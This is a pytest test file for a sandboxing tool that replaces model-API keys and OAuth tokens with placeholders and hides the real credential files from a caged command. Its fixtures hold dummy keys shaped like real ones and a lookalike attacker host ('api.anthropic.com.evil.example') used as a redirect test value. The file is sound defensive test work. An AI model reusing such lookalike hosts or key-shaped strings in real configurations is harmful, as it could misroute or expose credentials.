"""The model credentials of a caged command: placeholders inside, the real ones with the model gate outside.

``prepare`` on its own, then real cages (real engine and proxy) with a local server in place of the model API, and
the CLI bundled with the agent SDK as the caged command. No key or login of the machine is used."""
from __future__ import annotations

import http.server
import json
import os
import re
import subprocess
import sys
import textwrap
import threading
import time
from pathlib import Path

import pytest

from blackwall import cage, cage_model, config, hunt, model_gate, netcfg
from test_cage import env, set_scope  # noqa: F401  (env is a fixture)
from test_cage_fs import cage_only

KEY = "sk-ant-api03-REALKEYREALKEYREALKEY-0123456789abcdefTAIL"
TOKEN = "sk-ant-oat01-REALTOKENREALTOKENREALTOKEN-0123456789"
REFRESH = "sk-ant-ort01-REALREFRESHREALREFRESH-0123456789"
BASE = "http://127.0.0.1:8790"
ONBOARDED = json.dumps({"hasCompletedOnboarding": True}, indent=2).encode()


def login(path: Path, token: str = TOKEN, **kw) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps({"claudeAiOauth": {
        "accessToken": token, "refreshToken": REFRESH, "expiresAt": int((time.time() + 3600) * 1000),
        "scopes": ["user:inference", "user:profile"], "subscriptionType": "max", **kw},
        "mcpOAuth": {"srv": {"accessToken": "mcp-server-token-0123456789"}}}))
    return path


def prepare(tmp_path, environ, home=None, names=(".claude", ".claude.json"), **kw):
    out = tmp_path / "out"
    out.mkdir(exist_ok=True)
    return cage_model.prepare(dict(environ), out_dir=str(out), base_url=BASE, home_from=str(home) if home else "",
                              names=list(names), skip=cage.HOME_SKIP, **kw)


def sight(workdir=None, *earlier, shown=(), private=()) -> cage_model.Sight:
    wd = [str(workdir)] if workdir else []
    return cage_model.Sight([*wd, *map(str, shown)], list(map(str, private)), cage._system_dir, [*wd, *map(str, earlier)])


def overlay(acc) -> dict[str, bytes]:
    return {str(p.relative_to(acc.overlay)): p.read_bytes() for p in Path(acc.overlay).rglob("*") if p.is_file()}


# ==== prepare ================================================================================================
def test_environment_gets_placeholders_and_loses_the_other_ways(tmp_path, capsys):
    acc = prepare(tmp_path, {
        "ANTHROPIC_API_KEY": KEY, "CLAUDE_CODE_OAUTH_TOKEN": TOKEN, "MY_COPY": f"x {KEY}", "GH_TOKEN": "ghp_x",
        "ANTHROPIC_CUSTOM_HEADERS": f"Authorization: Bearer {TOKEN}\nanthropic-workspace-id: wrkspc_1",
        "ANTHROPIC_BASE_URL": "https://API.anthropic.com./", "CLAUDE_CODE_OAUTH_REFRESH_TOKEN": REFRESH})
    text = json.dumps(acc.env)
    assert acc.on and "REAL" not in text and acc.env["GH_TOKEN"] == "ghp_x"
    assert acc.env["ANTHROPIC_BASE_URL"] == BASE and "MY_COPY" not in acc.env
    assert "ANTHROPIC_CUSTOM_HEADERS" not in acc.env and "CLAUDE_CODE_OAUTH_REFRESH_TOKEN" not in acc.env
    got = {c.placeholder: (c.kind, c.secret(), c.workspace_id) for c in acc.credentials}
    assert got == {acc.env["ANTHROPIC_API_KEY"]: ("api-key", KEY, "wrkspc_1"),
                   acc.env["CLAUDE_CODE_OAUTH_TOKEN"]: ("oauth", TOKEN, "wrkspc_1")}
    assert "MY_COPY" in capsys.readouterr().err and "model gate: on" in acc.note and "REAL" not in repr(acc)


@pytest.mark.parametrize("extra", [{}, {"CLAUDE_CODE_USE_BEDROCK": "1", "AWS_SECRET_ACCESS_KEY": "a",
                                        "ANTHROPIC_CUSTOM_HEADERS": "X-Guard: 1"}], ids=["bash", "bedrock"])
def test_a_command_without_a_credential_keeps_its_environment(tmp_path, extra):
    e = {"PATH": "/bin", **extra}
    acc = prepare(tmp_path, e)
    assert not acc.on and acc.env == e and "model gate: off" in acc.note


@pytest.mark.parametrize("base", ["https://llm.corp.example/v1", "http://10.0.0.5:4000", "https://api.anthropic.com.evil.example"])
def test_another_base_address_keeps_everything_as_given(tmp_path, base):
    home = tmp_path / "home"
    login(home / ".claude" / ".credentials.json")
    e = {"ANTHROPIC_BASE_URL": base, "ANTHROPIC_AUTH_TOKEN": "gateway-token"}
    acc = prepare(tmp_path, e, home)
    assert acc.env == e and not acc.hide and "model gate: off (ANTHROPIC_BASE_URL" in acc.note
    # (all that is added: Claude Code's first-run screens are marked as done)
    assert overlay(acc) == {".claude/.credentials.json": (home / ".claude" / ".credentials.json").read_bytes(),
                            ".claude.json": ONBOARDED}


def test_a_base_address_in_the_user_settings_counts_too(tmp_path):
    home = tmp_path / "home"
    (home / ".claude").mkdir(parents=True)
    (home / ".claude" / "settings.json").write_text(json.dumps({"env": {"ANTHROPIC_BASE_URL": "https://llm.corp.example"}}))
    assert "llm.corp.example" in prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, home).note


def test_login_file_becomes_a_placeholder_and_is_read_again(tmp_path):
    home = tmp_path / "home"
    f = login(home / ".claude" / ".credentials.json")
    acc = prepare(tmp_path, {}, home)
    files = overlay(acc)
    doc = json.loads(files[".claude/.credentials.json"])
    assert list(doc) == ["claudeAiOauth"] and "refreshToken" not in doc["claudeAiOauth"]
    assert doc["claudeAiOauth"]["expiresAt"] / 1000 > time.time() + 30 * 86400
    assert b"REAL" not in b"".join(files.values()) and b"mcp-server-token" not in b"".join(files.values())
    (cred,) = acc.credentials
    assert cred.kind == "oauth" and cred.placeholder == doc["claudeAiOauth"]["accessToken"] and cred.secret() == TOKEN
    login(f, "sk-ant-oat01-RENEWED-0123456789abcdef")
    assert cred.secret() == "sk-ant-oat01-RENEWED-0123456789abcdef"
    f.write_text("{")                                                       # half written: the last one stands
    assert cred.secret() == "sk-ant-oat01-RENEWED-0123456789abcdef"
    assert str(f.resolve()) in acc.hide


def test_linked_and_oddly_placed_logins(tmp_path):
    home, dots = tmp_path / "home", tmp_path / "dots"
    login(dots / "cred.json")
    (home / ".claude").mkdir(parents=True)
    (home / ".claude" / ".credentials.json").symlink_to(dots / "cred.json")                 # a link inside an entry
    login(dots / "alt" / ".credentials.json", "sk-ant-oat01-OTHERREAL-0123456789abcdef")
    (home / ".config").mkdir()
    (home / ".config" / "claude").symlink_to(dots / "alt")                                  # an entry behind a link
    links = cage._home_links(home, [".config/claude"], [])
    acc = prepare(tmp_path, {}, home, names=(".claude", ".config/claude"), links=links)
    files = overlay(acc)
    assert set(files) == {".claude/.credentials.json", ".config/claude/.credentials.json", ".claude.json"}
    assert b"REAL" not in b"".join(files.values()) and len(acc.credentials) == 2
    assert {str((dots / "cred.json").resolve()), str((dots / "alt" / ".credentials.json").resolve())} <= set(acc.hide)
    dst = tmp_path / "dst"
    dst.mkdir()
    cage._copy_home(str(home), str(dst), [".claude", ".config/claude"], links, acc.overlay)
    assert not (dst / ".claude" / ".credentials.json").is_symlink()
    assert b"REAL" not in b"".join(p.read_bytes() for p in dst.rglob("*") if p.is_file())


def test_keys_in_config_files(tmp_path, capsys):
    home = tmp_path / "home"
    (home / ".claude" / "notes").mkdir(parents=True)
    (home / ".claude.json").write_text(json.dumps({
        "primaryApiKey": KEY, "theme": "dark", "customApiKeyResponses": {"approved": [KEY[-20:]]},
        "mcpServers": {"x": {"env": {"K": "sk-ant-api03-ANOTHERREALKEY-0123456789"}}}}))
    (home / ".claude" / "settings.json").write_text(json.dumps({
        "apiKeyHelper": "echo x", "model": "opus",
        "env": {"ANTHROPIC_AUTH_TOKEN": TOKEN, "ANTHROPIC_BASE_URL": "https://api.anthropic.com", "FOO": "1"}}))
    (home / ".claude" / "notes" / "k.txt").write_text(f"key={KEY}\n")
    (home / ".claude" / "notes" / "b.bin").write_bytes(b"\0" + KEY.encode() + b"\0end")
    (home / ".claude" / "notes" / "plain.md").write_text("write sk-ant-... here")
    (home / ".claude" / "projects").mkdir()
    (home / ".claude" / "projects" / "t.jsonl").write_text(KEY)                 # never copied: not looked at
    acc = prepare(tmp_path, {}, home)
    files = overlay(acc)
    assert set(files) == {".claude.json", ".claude/settings.json", ".claude/notes/k.txt", ".claude/notes/b.bin"}
    assert b"REAL" not in b"".join(files.values())
    main, sett = json.loads(files[".claude.json"]), json.loads(files[".claude/settings.json"])
    by_kind = {c.kind: c for c in acc.credentials}
    assert main["primaryApiKey"] == by_kind["api-key"].placeholder and by_kind["api-key"].secret() == KEY
    # Claude Code asks about a key it does not know by its last 20 characters
    assert main["customApiKeyResponses"]["approved"] == [main["primaryApiKey"][-20:]] and main["theme"] == "dark"
    assert sett == {"model": "opus", "env": {"ANTHROPIC_AUTH_TOKEN": by_kind["oauth"].placeholder, "FOO": "1"}}
    assert len(files[".claude/notes/b.bin"]) == len(KEY) + 5
    assert main["primaryApiKey"] in files[".claude/notes/k.txt"].decode()


def test_a_home_too_large_to_search_is_refused(tmp_path, monkeypatch):
    """The copy's own limit does not count replaced files, so it would let the unsearched rest in."""
    home = tmp_path / "home"
    (home / ".claude").mkdir(parents=True)
    for n in "ab":
        (home / ".claude" / n).write_text(KEY + "x" * 600)
    monkeypatch.setattr(cage_model, "MAX_SCAN", 1000)
    with pytest.raises(OSError, match="narrow it with --home-keep"):
        prepare(tmp_path, {}, home)


def test_a_named_pipe_does_not_hang_the_launcher(tmp_path):
    home, wd = tmp_path / "home", tmp_path / "wd"
    (home / ".claude").mkdir(parents=True)
    (wd / ".claude").mkdir(parents=True)
    for p in (home / ".claude" / "p", home / ".claude" / "settings.json", home / ".claude.json",
              wd / ".claude" / "settings.json"):            # the last: an earlier cage could have left it there
        os.mkfifo(p)
    login(home / "real")
    (home / ".claude" / ".credentials.json").symlink_to(home / "real")          # a link to a file is still read
    done: list = []
    t = threading.Thread(target=lambda: done.append(prepare(tmp_path, {}, home, sight=sight(wd))), daemon=True)
    t.start()
    t.join(10)
    assert done and set(overlay(done[0])) == {".claude/.credentials.json", ".claude.json"} and done[0].on


# ==== the real files are hidden wherever they lie ============================================================
def hidden(tmp_path, monkeypatch, environ, *, home, home_from="", workdir="", ro=(), account="", config_dir="",
           names=(".claude", ".claude.json")) -> dict:
    """What the plan of a cage hides, with tmp_path standing for a place outside every private mount."""
    monkeypatch.setattr(cage, "_SCRATCH_DIRS", ())
    monkeypatch.setattr(cage, "_account_home", lambda: str(account))
    acc = prepare(tmp_path, environ, home_from, names=names, homes=[str(h) for h in (home, account) if h],
                  config_dir=str(config_dir), sight=sight(workdir, shown=ro, private=[home]))
    plan = {"workdir": str(workdir or tmp_path / "nowhere"), "ro_paths": list(map(str, ro)), "home": str(home),
            "home_from": str(home_from), "hide_files": [], "cover_dirs": []}
    cage._keep_out(plan, acc.hide, acc.hide_dirs)
    return plan


def keyed(d: Path, name: str = ".claude.json") -> Path:
    d.mkdir(parents=True, exist_ok=True)
    (d / name).write_text(json.dumps({"primaryApiKey": KEY}))
    return d


@pytest.mark.parametrize("environ", [{}, {"ANTHROPIC_API_KEY": KEY}], ids=["no key", "key"])
@pytest.mark.parametrize("told", [True, False], ids=["", "clean-env"])
def test_a_config_dir_elsewhere_is_hidden_without_a_login_file(tmp_path, monkeypatch, environ, told):
    """CLAUDE_CONFIG_DIR with a Console login (primaryApiKey), also when --clean-env keeps the variable from the command."""
    d = keyed(tmp_path / "srv" / "claude")
    plan = hidden(tmp_path, monkeypatch, {**environ, **({"CLAUDE_CONFIG_DIR": str(d)} if told else {})},
                  home=tmp_path / "home", config_dir=d)
    assert plan["cover_dirs"] == [str(d)]


def test_the_accounts_home_is_hidden_when_home_names_another(tmp_path, monkeypatch, capsys):
    real = tmp_path / "real"
    login(real / ".claude" / ".credentials.json")
    plan = hidden(tmp_path, monkeypatch, {}, home=tmp_path / "home", account=real)
    assert plan["cover_dirs"] == [str(real / ".claude")] and "account's home" not in capsys.readouterr().err
    keyed(real, ".claude.json.backup")
    (tmp_path / "out").rename(tmp_path / "out1")
    plan = hidden(tmp_path, monkeypatch, {}, home=tmp_path / "home", account=real)
    assert plan["cover_dirs"] == [str(real)] and "account's home" in capsys.readouterr().err     # (one mount: not the one below)


def test_linked_settings_and_a_home_from_that_keeps_less(tmp_path, monkeypatch):
    dots, home, agent = keyed(tmp_path / "dots"), tmp_path / "home", keyed(tmp_path / "agent")
    home.mkdir()
    (home / ".claude.json").symlink_to(dots / ".claude.json")
    plan = hidden(tmp_path, monkeypatch, {}, home=home, home_from=agent, names=(".gitconfig",))
    assert set(plan["cover_dirs"]) == {str(dots), str(agent)}


def backup(d: Path) -> Path:
    keyed(d / "backups", ".claude.json.backup.1766500000000")
    return d / "backups"


def test_claudes_directory_under_ro_is_searched(tmp_path, monkeypatch):
    """Claude Code keeps copies of .claude.json, key and all, in backups/ and writes new ones while a cage runs."""
    home = tmp_path / "home"
    d = home / ".claude"
    b = backup(d)
    (d / "projects" / "p").mkdir(parents=True)
    (d / "projects" / "p" / "a.jsonl").write_text(f'{{"text": "{KEY}"}}\n')
    (d / "projects" / "p" / "b.jsonl").write_text('{"text": "sk-ant-..."}\n')
    (d / "settings.json.bak").write_text(json.dumps({"env": {"ANTHROPIC_AUTH_TOKEN": "not-an-sk-ant-token"}}))
    monkeypatch.setattr(cage_model, "MAX_PARSE", 64)                    # the transcript is read in pieces
    plan = hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, ro=[d])
    want = {str(b), str(d / "projects" / "p" / "a.jsonl")}
    assert not plan["cover_dirs"] and want <= set(plan["hide_files"]) and str(d / "projects" / "p" / "b.jsonl") not in plan["hide_files"]
    monkeypatch.setattr(cage_model, "MAX_PARSE", 1 << 20)
    (tmp_path / "out").rename(tmp_path / "out1")
    plan = hidden(tmp_path, monkeypatch, {}, home=home, ro=[d / "projects", d / "settings.json.bak"])       # parts of it
    assert set(plan["hide_files"]) == {str(d / "projects" / "p" / "a.jsonl"), str(d / "settings.json.bak")}


def test_links_in_claudes_directory_are_followed(tmp_path, monkeypatch):
    home, dots = tmp_path / "home", tmp_path / "dots"
    (home / ".claude").mkdir(parents=True)
    backup(dots)
    (dots / "skills" / "s").mkdir(parents=True)
    (dots / "skills" / "s" / "SKILL.md").write_text("no key here")
    (dots / "notes" / "deep").mkdir(parents=True)
    (dots / "notes" / "deep" / "k.txt").write_text(KEY)
    (dots / "notes" / "again").symlink_to(dots / "notes")                                   # a circle
    (dots / "projects").mkdir()
    (dots / "projects" / "t.jsonl").write_text("{}")
    for n in ("backups", "skills", "notes", "projects"):
        (home / ".claude" / n).symlink_to(dots / n)
    plan = hidden(tmp_path, monkeypatch, {}, home=home, home_from=home)
    assert set(plan["cover_dirs"]) - {str(home)} == \
        {str(dots / n) for n in ("backups", "projects", "notes/deep")}                      # not the skills
    (tmp_path / "out").rename(tmp_path / "out1")
    plan = hidden(tmp_path, monkeypatch, {}, home=home, home_from=home, ro=[dots])
    assert set(plan["hide_files"]) - {str(next((dots / "backups").iterdir()))} == \
        {str(dots / "backups"), str(dots / "notes" / "deep" / "k.txt")}


def test_a_config_dir_elsewhere_becomes_a_clean_copy(tmp_path):
    d, home = tmp_path / "srv" / "claude", tmp_path / "home"
    login(d / ".credentials.json")
    (d / ".claude.json").write_text(json.dumps({"theme": "dark", "customApiKeyResponses": {"approved": [KEY[-20:]]}}))
    backup(d)
    (d / "hooks").mkdir()
    (d / "hooks" / "h.sh").write_text("echo hi")
    (d / "hooks" / "h.sh").chmod(0o755)
    (d / "notes.txt").write_text(KEY)
    (d / "wd").mkdir()                                                  # the work dir lies in it
    (d / "wd" / "big").write_text("x")
    (tmp_path / "skills").mkdir()
    (d / "skills").symlink_to(tmp_path / "skills")
    (d / "same").symlink_to("hooks/h.sh")
    acc = prepare(tmp_path, {"HOME": str(home), "CLAUDE_CONFIG_DIR": str(d), "ANTHROPIC_API_KEY": KEY},
                  sight=cage_model.Sight([str(d / "wd")], [str(home)], cage._system_dir))
    top = Path(acc.overlay) / cage_model.CONFIG_COPY
    assert acc.env["CLAUDE_CONFIG_DIR"] == str(home / cage_model.CONFIG_COPY) and str(d) in acc.hide_dirs
    assert sorted(p.name for p in top.iterdir()) == [".claude.json", ".credentials.json", "hooks", "notes.txt", "same", "skills"]
    assert os.access(top / "hooks" / "h.sh", os.X_OK) and (top / "same").read_text() == "echo hi"
    assert os.readlink(top / "skills") == str(tmp_path / "skills")
    assert b"REAL" not in b"".join(overlay(acc).values()) and {c.kind for c in acc.credentials} == {"api-key", "oauth"}
    doc = json.loads((top / ".claude.json").read_text())
    assert doc == {"theme": "dark", "hasCompletedOnboarding": True,
                   "customApiKeyResponses": {"approved": [acc.env["ANTHROPIC_API_KEY"][-20:]]}}


def test_a_config_dir_too_large_to_copy_gives_its_settings(tmp_path, monkeypatch, capsys):
    d = keyed(tmp_path / "claude")
    (d / "blob").write_bytes(b"x" * 3000)
    monkeypatch.setattr(cage_model, "MAX_SCAN", 4000)
    acc = prepare(tmp_path, {"HOME": str(tmp_path / "home"), "CLAUDE_CONFIG_DIR": str(d)})
    assert acc.on and list(overlay(acc)) == [f"{cage_model.CONFIG_COPY}/.claude.json"] and "too large" in capsys.readouterr().err


# ==== an earlier cage could write to the work dir ============================================================
def test_nothing_changes_for_a_command_without_a_key(tmp_path):
    """~/.claude (without a credential) as the work dir, and a plain shell."""
    d = tmp_path / "home" / ".claude"
    (d / "skills").mkdir(parents=True)
    for wd in (d, d / "skills"):
        acc = prepare(tmp_path, {"HOME": str(tmp_path / "home")}, homes=[str(tmp_path / "home")], sight=sight(wd))
        assert not acc.on and not acc.hide


@pytest.mark.parametrize("told", [True, False], ids=["CLAUDE_CONFIG_DIR", "home"])
@pytest.mark.parametrize("wd, earlier, link", [("a", "", ""), ("a/conf/.claude", "", ""), ("a/conf/.claude/skills", "", ""),
                                               ("b", "a", ""), ("b", "a/conf", ""), ("b", "a", "conf"), ("b", "c", "a/conf")])
def test_claudes_directory_where_a_cage_can_write_is_refused(tmp_path, wd, earlier, link, told):
    d = tmp_path / "a" / "conf" / ".claude"
    for p in (d / "skills", tmp_path / "b", tmp_path / "c"):
        p.mkdir(parents=True)
    if link:                            # the way to it leads through such a place, or into it
        (tmp_path / link).rename(tmp_path / "c" / "real") if link == "a/conf" else None
        (tmp_path / link).symlink_to(tmp_path / ("c/real" if link == "a/conf" else "a/conf"))
        d = tmp_path / link / ".claude"
    e = {"ANTHROPIC_API_KEY": KEY, "HOME": str(d.parent), **({"CLAUDE_CONFIG_DIR": str(d)} if told else {})}
    with pytest.raises(OSError, match=f"(lies|linked) .*{'CLAUDE_CONFIG_DIR' if told else 'your Claude directory'} |"
                       f"{'CLAUDE_CONFIG_DIR' if told else 'your Claude directory'} .* lies in"):
        prepare(tmp_path, e, homes=[str(d.parent)], sight=sight(tmp_path / wd, *([tmp_path / earlier] if earlier else [])))


@pytest.mark.parametrize("name", ["settings.json", ".credentials.json"])
def test_a_settings_file_linked_from_where_a_cage_can_write_is_refused(tmp_path, name):
    """It could name another address for the key, or somebody else's key for the gate."""
    home, dots = tmp_path / "home", tmp_path / "dots"
    (home / ".claude").mkdir(parents=True)
    dots.mkdir()
    (dots / name).write_text(json.dumps({"env": {"ANTHROPIC_BASE_URL": "http://10.0.0.9"}}))
    (home / ".claude" / name).symlink_to(dots / name)
    for places in ((dots,), (tmp_path / "wd", dots)):
        with pytest.raises(OSError, match="the Claude settings file"):
            prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, home, sight=sight(*places))
    acc = prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, home, sight=sight(tmp_path / "wd"))                 # the user's own
    assert ("10.0.0.9" in acc.note) is (name == "settings.json")


@pytest.mark.parametrize("to", ["/", "/usr/lib", "/srv", "work"])
@pytest.mark.parametrize("name", ["cache", "backups"])
def test_a_link_does_not_end_the_search(tmp_path, monkeypatch, name, to):
    """conf/cache -> / counted as "all of it is hidden", and nothing was searched; backups -> /usr/lib hid that."""
    home = tmp_path / "home"
    d = home / ".claude" / "projects"
    d.mkdir(parents=True)
    (d / "t.jsonl").write_text(KEY)
    (tmp_path / "work" / "wd").mkdir(parents=True)
    (home / ".claude" / "notes").symlink_to(tmp_path / "work" / "wd")
    (home / ".claude" / name).symlink_to(tmp_path / "work" if to == "work" else to)
    plan = hidden(tmp_path, monkeypatch, {}, home=home, workdir=tmp_path / "work" / "wd", ro=[home / ".claude"])
    assert plan["hide_files"] == [str(d / "t.jsonl")]
    (tmp_path / "out").rename(tmp_path / "out1")
    (tmp_path / "work" / "wd" / "k").write_text(KEY)        # the work dir is shown, also below a hidden directory
    with pytest.raises(cage.CageError, match="lies in the work dir"):
        hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, workdir=tmp_path / "work" / "wd")


@pytest.mark.parametrize("shut", ["repo/a/k.txt", "repo/a", "repo"])
def test_what_cannot_be_searched_in_the_work_dir_is_refused(tmp_path, monkeypatch, shut):
    home, repo = skill_repo(tmp_path)
    (repo / "a").mkdir()
    (repo / "a" / "k.txt").write_text(KEY)
    (tmp_path / shut).chmod(0)
    try:
        with pytest.raises(cage.CageError, match="cannot be read to rule that out"):
            hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, workdir=repo)
        (tmp_path / "out").rename(tmp_path / "out1")
        monkeypatch.setattr(os, "getuid", lambda: 12345)    # somebody else's (a container's data): no command can open it
        if shut != "repo/a/k.txt" or os.geteuid():
            assert not hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, workdir=repo)["hide_files"]
    finally:
        (tmp_path / shut).chmod(0o700)


def test_what_cannot_be_read_is_not_copied(tmp_path, capsys):
    home, dst = tmp_path / "home", tmp_path / "dst"
    (home / ".claude" / "d").mkdir(parents=True)
    dst.mkdir()
    for n in ("n.txt", "d/x", "ok"):
        (home / ".claude" / n).write_text(KEY if n != "ok" else "fine")
    (home / ".claude" / "n.txt").chmod(0)
    (home / ".claude" / "d").chmod(0)
    try:
        acc = prepare(tmp_path, {}, home)
        assert sorted(acc.leave) == [".claude/d", ".claude/n.txt"] and "cannot be read" in capsys.readouterr().err
    finally:
        (home / ".claude" / "n.txt").chmod(0o600)           # (the helper in the cage can read it)
        (home / ".claude" / "d").chmod(0o700)
    cage._copy_home(str(home), str(dst), [".claude"], {}, acc.overlay, acc.leave)
    assert os.listdir(dst / ".claude") == ["ok"]


def test_a_copied_home_entry_is_not_followed_out_of_a_place(tmp_path, capsys):
    home, ssh, dots = tmp_path / "agent", tmp_path / "ssh", tmp_path / "dots"
    for d in (home, ssh, dots):
        d.mkdir()
    (dots / "claude").symlink_to(ssh)
    (dots / "git").write_text("x")
    (home / ".claude").symlink_to(dots / "claude")
    (home / ".gitconfig").symlink_to(dots / "git")
    links = cage._home_links(home, [".claude", ".gitconfig"], [], [str(tmp_path / "wd"), str(dots)])
    assert links == {".claude": "", ".gitconfig": str(dots / "git")} and "a caged command can have chosen" in capsys.readouterr().err
    assert cage._home_links(home, [".claude"], [], [str(tmp_path / "wd")]) == {".claude": str(ssh)}


@pytest.mark.parametrize("path, want", [
    ("wd/x", ""), ("wd", ""), ("in/x", ""), ("wd/back/x", "wd/back"), ("round/x", "wd/back"), ("other/x", ""), ("wd/../other/x", ""),
    ("wd/self/x", ""), ("wd/sub/up", "wd/sub/up"), ("missing/x", ""), ("moved/x", "")])
def test_the_way_out_of_a_place(tmp_path, monkeypatch, path, want):
    for n in ("wd/sub", "other", "new"):
        (tmp_path / n).mkdir(parents=True)
    for link, to in (("in", "wd"), ("wd/back", tmp_path / "other"), ("round", tmp_path / "other" / ".." / "wd" / "back"),
                     ("wd/self", "../wd/sub"), ("wd/sub/up", "../../other"),
                     ("moved", "new")):         # (the last: an earlier work dir that the user moved, with a link in its old place)
        (tmp_path / link).symlink_to(to)
    monkeypatch.chdir(tmp_path)
    places = [str(tmp_path / "wd"), str(tmp_path / "moved")]
    for p in (path, str(tmp_path / path)):
        real, link = cage._way_out(p, places)
        assert link == (str(tmp_path / want) if want else "") and real == os.path.realpath(p)


def chain(first: Path, target: Path, n: int) -> None:
    """``n`` links, one to the next, from ``first`` to ``target``."""
    names = [first, *(first.with_name(f".l{i}") for i in range(1, n)), target]
    for a, b in zip(names, names[1:], strict=False):
        a.symlink_to(b)


def test_more_links_than_the_kernel_follows_are_no_path(tmp_path, capsys):
    """The walk used to stop at the last one it knew, inside the work dir, and the next look went on from there."""
    (tmp_path / "wd").mkdir()
    (tmp_path / "other").mkdir()
    chain(tmp_path / "ok", tmp_path / "other", 40)
    chain(tmp_path / "wd" / "long", tmp_path / "other", 41)
    (tmp_path / "circle").symlink_to("circle")
    places = [str(tmp_path / "wd")]
    assert cage._way_out(str(tmp_path / "ok"), places) == (str(tmp_path / "other"), "")
    for p in (tmp_path / "wd" / "long", tmp_path / "circle" / "x"):
        with pytest.raises(cage.CageError, match="more than 40 links, or in a circle"):
            cage._way_out(str(p), places)
    (tmp_path / "home").mkdir()                         # of a copied home only that entry is left out
    (tmp_path / "home" / ".gitconfig").symlink_to(".gitconfig")
    assert cage._home_links(tmp_path / "home", [".gitconfig"], [], places) == {".gitconfig": ""}
    assert "not copied into the private home" in capsys.readouterr().err


def test_the_current_directory_is_the_one_the_shell_names(tmp_path, monkeypatch):
    wd, other = tmp_path / "wd", tmp_path / "other"
    (other / "sub").mkdir(parents=True)
    wd.mkdir()
    (wd / "api").symlink_to(other)
    monkeypatch.chdir(wd / "api")
    places, args = [str(wd)], (tmp_path / "home", [])
    for pwd in (str(wd / "api"), f"{wd}/./api/sub/.."):
        monkeypatch.setenv("PWD", pwd)
        with pytest.raises(cage.CageError, match="the current directory .* leads through the link .*/wd/api"):
            cage._resolve_workdir(None, *args, places)
        for rel in (".", "sub"):
            with pytest.raises(cage.CageError, match="--ro .* leads through the link .*/wd/api"):
                cage._vetted("--ro", rel, places)
        assert cage._resolve_workdir(str(other), *args, places) == other        # named: meant
    for pwd in (str(wd), "api", ".", "", str(tmp_path / "none")):      # another program's, or none
        monkeypatch.setenv("PWD", pwd)
        assert cage._resolve_workdir(None, *args, places) == other
    monkeypatch.setenv("PWD", str(wd / "api"))
    (tmp_path / "gone").mkdir()
    monkeypatch.chdir(tmp_path / "gone")
    (tmp_path / "gone").rmdir()
    with pytest.raises(cage.CageError, match="the current directory cannot be used"):
        cage._resolve_workdir(None, *args, places)
    assert cage._resolve_workdir(str(other), *args, places) == other


def tool(path: Path) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("#!/bin/sh\n")
    path.chmod(0o755)
    return path


def test_a_command_behind_a_link_in_the_work_dir(tmp_path):
    """Usual links work (node_modules/.bin, a venv on the system's Python); one into the hidden home is refused."""
    home, wd = tmp_path / "home", tmp_path / "home" / "wd"
    cli, uv = tool(wd / "node_modules" / "x" / "cli.js"), tool(home / ".local" / "uv" / "cpython-3.13.1" / "bin" / "python3.13")
    (uv.parents[2] / "cpython-3.13").symlink_to("cpython-3.13.1")
    links = {"node_modules/.bin/x": "../x/cli.js", ".venv/bin/python": "/usr/bin/env",
             "uvenv/bin/python": uv.parents[2] / "cpython-3.13" / "bin" / "python3.13", "own/bin/python": os.path.realpath(sys.executable)}
    for n, to in links.items():
        (wd / n).parent.mkdir(parents=True, exist_ok=True)
        (wd / n).symlink_to(to)

    def paths(name: str, *extra: Path, places=(wd,)) -> list[str]:
        got = cage._tool_paths([str(wd / name)], list(map(str, extra)), home, [], list(map(str, places)))
        own = {*cage._own_dirs(), *cage._way(sys.executable)[1]}        # (a Python from uv: with the link on the way to it)
        return [p for p in got if p not in own and not p.endswith("mcp_server.py")]
    for name in ("node_modules/.bin/x", ".venv/bin/python", "own/bin/python"):      # (nothing to add: /usr is visible as it is)
        assert paths(name) == []
    other = (tmp_path / "other", wd)                                            # the same in an earlier work dir
    assert paths("node_modules/.bin/x", places=other) == [str(wd / "node_modules" / ".bin"), str(cli.parent)]
    assert paths(".venv/bin/python", places=other) == [str(wd / ".venv" / "bin")]
    for places in ((wd,), other):
        with pytest.raises(cage.CageError, match="the directory of all its versions"):
            paths("uvenv/bin/python", places=places)
    install = uv.parents[1]                                                     # named by the user: with the link on the way
    assert paths("uvenv/bin/python", install) == [str(install), str(install.parent / "cpython-3.13")]
    (wd / "bin").symlink_to(home / ".local")                                    # a directory on the way
    tool(home / ".local" / "t").unlink()
    (home / ".local" / "t").symlink_to("/usr/bin/env")
    with pytest.raises(cage.CageError, match="leads through the link"):
        paths("bin/t")


# ==== the list of earlier work dirs ==========================================================================
@pytest.fixture
def listed(tmp_path, monkeypatch) -> Path:
    monkeypatch.setenv("BLACKWALL_DB", str(tmp_path / "data" / "x.db"))
    return tmp_path / "data" / "cage-workdirs.jsonl"


def test_work_dirs_are_remembered(tmp_path, listed, monkeypatch, capsys):
    assert cage._earlier_workdirs() == []
    odd = str(tmp_path / 'a "b"\n\udce9')
    for d in ("/gone/1", odd, str(tmp_path), "/gone/1"):
        assert cage._remember_workdir(d) == str(listed)
    assert cage._earlier_workdirs() == [odd, str(tmp_path), "/gone/1"]
    assert listed.stat().st_mode & 0o777 == 0o600 and os.listdir(listed.parent) == [listed.name]
    monkeypatch.setattr(cage, "WORKDIRS_MAX", 3)
    (tmp_path / "x").mkdir()
    cage._remember_workdir(str(tmp_path / "x"))                                 # full: what is gone goes first
    assert cage._earlier_workdirs() == [str(tmp_path), str(tmp_path / "x")] and not capsys.readouterr().err
    monkeypatch.setattr(cage, "WORKDIRS_MAX", 1)
    cage._remember_workdir(str(tmp_path / "data"))
    assert cage._earlier_workdirs() == [str(tmp_path / "data")] and "forgotten" in capsys.readouterr().err


def test_a_line_can_be_taken_out_of_the_list_by_hand(listed):
    """As the refusals and the README say: any line, the last one too, with an editor that leaves an empty line."""
    dirs = ["/p/1", "/p/2", "/p/3"]
    for gone in range(3):
        for d in dirs:
            cage._remember_workdir(d)
        lines = listed.read_text().splitlines()
        assert len(lines) == 3
        listed.write_text("\n".join(lines[:gone] + lines[gone + 1:]) + "\n\n")
